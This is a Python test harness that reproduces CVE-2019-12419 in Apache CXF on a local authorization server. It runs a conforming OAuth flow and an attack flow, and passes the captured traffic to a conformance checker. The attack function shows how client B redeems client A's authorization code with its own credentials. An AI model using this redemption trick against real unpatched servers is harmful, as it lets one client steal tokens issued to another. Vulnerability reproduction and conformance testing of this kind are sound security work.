"""CVE-2019-12419 (GHSA-cw6w-q88j-6mqf), Apache CXF 3.2.10 (affected) vs 3.2.11 (fixed), with the Logger that records
the authenticated client of the token request and the shipped IdP model with I2b/I3b (model.json = that model with
the redirect URI in C1/I1).

Usage: run_case.py <release> <build dir> <secrets env file> <logger jar> <scratch dir>
  <build dir> holds <release>/lib/ (the CXF jars from Maven Central) and app/classes-<release>/ (AsMain.java compiled).
  conforming : client A obtains a code and redeems it with its own credentials (HTTP Basic A, client_id=A in the body).
  attack     : the advisory's attack: client B redeems A's code, authenticating with ITS OWN credentials (HTTP Basic B)
               and naming the victim in the body (client_id=A).
Ports: AS 11370, Logger listeners 11372 (User-Agent) and 11371 (Client). Redirect URI on 11379 (not served).
Adapted from _rs-work/idp-bind1/case2-cxf-clientbind/run_case2.py. Secrets come from a file outside the repository.
"""
import base64, json, os, secrets, socket, subprocess, sys, time, urllib.parse
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from http_min import Client

release, build, secfile, LOGGER, SCRATCH = sys.argv[1:6]
MODEL = os.path.join(HERE, 'model.json')
JAVA = '/Library/Java/JavaVirtualMachines/temurin-17.jdk/Contents/Home/bin/java'
AS_PORT, P_UA, P_CLIENT = 11370, 11372, 11371
ISSUER = f'http://localhost:{AS_PORT}'
REDIRECT = 'http://localhost:11379/cb'
SEC = dict(l.strip().split('=', 1) for l in open(secfile) if '=' in l)
SCEN = os.environ.get('SCENARIOS', 'conforming,attack').split(',')


def listening(port):
    s = socket.socket()
    try:
        s.settimeout(0.3)
        return s.connect_ex(('127.0.0.1', port)) == 0
    finally:
        s.close()


def wait(port, up=True, tries=240):
    for _ in range(tries):
        if listening(port) == up:
            return True
        time.sleep(0.25)
    return False


def logger_config():
    return {
        'protocol': 'OIDC', 'sessionId': f'backlog-item3-cxf-{release}', 'webapp': '', 'eventLog': 'events.jsonl',
        'keepAnomalous': True, 'defaultSource': 'User-Agent',
        'listeners': {str(P_UA): 'User-Agent', str(P_CLIENT): 'Client'},
        'endpoints': [
            {'actor': 'AS', 'host': f'localhost:{AS_PORT}', 'path': '/authorize', 'methods': ['GET']},
            {'actor': 'AS', 'host': f'localhost:{AS_PORT}', 'path': '/token', 'methods': ['POST']}],
        'labels': [
            {'label': 'AuthRequest', 'generic': 'Request', 'path': '/authorize',
             'mandatoryParams': ['response_type', 'client_id', 'redirect_uri']},
            {'label': 'AuthResponse', 'generic': 'Response', 'path': '/authorize', 'requiredParams': ['code']},
            {'label': 'TokenRequest', 'generic': 'Request', 'path': '/token', 'mandatoryParams': ['grant_type', 'code']},
            {'label': 'TokenResponse', 'generic': 'Response', 'path': '/token', 'mandatoryParams': ['access_token']}],
        # authenticated_client: the client that authenticates the token request (user name of the Basic credentials)
        'metadata': ['response_type', 'client_id', 'redirect_uri', 'scope', 'state', 'code', 'grant_type',
                     'access_token', 'token_type', 'expires_in', 'error', 'error_description', 'Location',
                     'authenticated_client']}


def basic(user, secret):
    return 'Basic ' + base64.b64encode(f'{user}:{secret}'.encode()).decode()


def authorize(c, steps):
    q = urllib.parse.urlencode({'response_type': 'code', 'client_id': SEC['CLIENT_A_ID'], 'redirect_uri': REDIRECT,
                                'scope': 'read', 'state': secrets.token_urlsafe(8)})
    st, h, _ = c.request('GET', f'{ISSUER}/authorize?{q}', headers={'Authorization': basic(SEC['AS_USER'], SEC['AS_PASSWORD'])})
    steps.append(['authorize', st])
    loc = h.get('Location', '')
    assert loc.startswith(REDIRECT + '?'), 'no authorization response'
    return urllib.parse.parse_qs(urllib.parse.urlparse(loc).query)['code'][0]


def token(c, code, auth_user, auth_secret, body_client, steps, label):
    data = {'grant_type': 'authorization_code', 'code': code, 'redirect_uri': REDIRECT, 'client_id': body_client}
    st, h, body = c.request('POST', f'{ISSUER}/token', headers={'Authorization': basic(auth_user, auth_secret)}, data=data)
    try:
        j = json.loads(body)
    except ValueError:
        j = {}
    steps.append([label, st, 'token_issued' if st == 200 and 'access_token' in j else 'no_token', j.get('error', '')])


def one_run(scenario, n):
    name = f'{release}-{scenario}-{n}'
    d = os.path.join(HERE, 'runs', name)
    os.makedirs(d)
    json.dump(logger_config(), open(os.path.join(d, 'config.json'), 'w'), indent=1)
    assert wait(P_UA, up=False) and wait(P_CLIENT, up=False), 'a Logger port is still in use'
    proxy = subprocess.Popen([JAVA, '-cp', LOGGER, 'eu.fbk.msclogger.StandaloneProxy', 'config.json'], cwd=d,
                             stdout=open(os.path.join(SCRATCH, f'proxy-{name}.log'), 'w'), stderr=subprocess.STDOUT)
    steps, code = [], None
    try:
        assert wait(P_UA) and wait(P_CLIENT), 'proxy not listening'
        code = authorize(Client(P_UA), steps)
        back = Client(P_CLIENT)
        if scenario == 'conforming':
            token(back, code, SEC['CLIENT_A_ID'], SEC['CLIENT_A_SECRET'], SEC['CLIENT_A_ID'], steps, 'token-A-auth-A-body')
        elif scenario == 'attack':
            token(back, code, SEC['CLIENT_B_ID'], SEC['CLIENT_B_SECRET'], SEC['CLIENT_A_ID'], steps, 'token-B-auth-A-body')
        time.sleep(1.0)
    finally:
        proxy.terminate()
        proxy.wait()
    cap = open(os.path.join(d, 'events.jsonl')).read()
    for secret in [code, SEC['CLIENT_A_SECRET'], SEC['CLIENT_B_SECRET'], SEC['AS_PASSWORD'],
                   basic(SEC['CLIENT_A_ID'], SEC['CLIENT_A_SECRET'])[6:], basic(SEC['CLIENT_B_ID'], SEC['CLIENT_B_SECRET'])[6:],
                   basic(SEC['AS_USER'], SEC['AS_PASSWORD'])[6:]]:
        assert secret and secret not in cap, 'a secret or the code is in the capture'
    json.dump({'mode': scenario, 'steps': steps}, open(os.path.join(d, 'driver-summary.json'), 'w'))
    out = os.path.join(d, 'checker-report.json')
    subprocess.run([JAVA, '-cp', LOGGER, 'eu.fbk.msclogger.conformance.Checker', MODEL,
                    os.path.join(d, 'events.jsonl'), '--json', out], stdout=subprocess.DEVNULL)
    rep = json.load(open(out))[0]
    print(name, steps[-1], sorted({v['code'] for v in rep['violations']}), flush=True)


if __name__ == '__main__':
    assert not listening(AS_PORT), 'the AS port is in use'
    applog = open(os.path.join(SCRATCH, f'as-cxf-{release}.log'), 'w')
    cp = os.path.join(build, 'app', f'classes-{release}') + ':' + os.path.join(build, release, 'lib', '*')
    env = dict(os.environ, AS_PORT=str(AS_PORT), AS_USER=SEC['AS_USER'], AS_PASSWORD=SEC['AS_PASSWORD'],
               CLIENT_A_ID=SEC['CLIENT_A_ID'], CLIENT_A_SECRET=SEC['CLIENT_A_SECRET'],
               CLIENT_B_ID=SEC['CLIENT_B_ID'], CLIENT_B_SECRET=SEC['CLIENT_B_SECRET'], REDIRECT_URI=REDIRECT)
    app = subprocess.Popen([JAVA, '-cp', cp, 'demo.AsMain'], env=env, stdout=applog, stderr=subprocess.STDOUT, cwd=SCRATCH)
    try:
        assert wait(AS_PORT, tries=480), 'authorization server not listening'
        for scenario in SCEN:
            for n in range(1, 6):
                one_run(scenario, n)
    finally:
        app.terminate()
        app.wait()
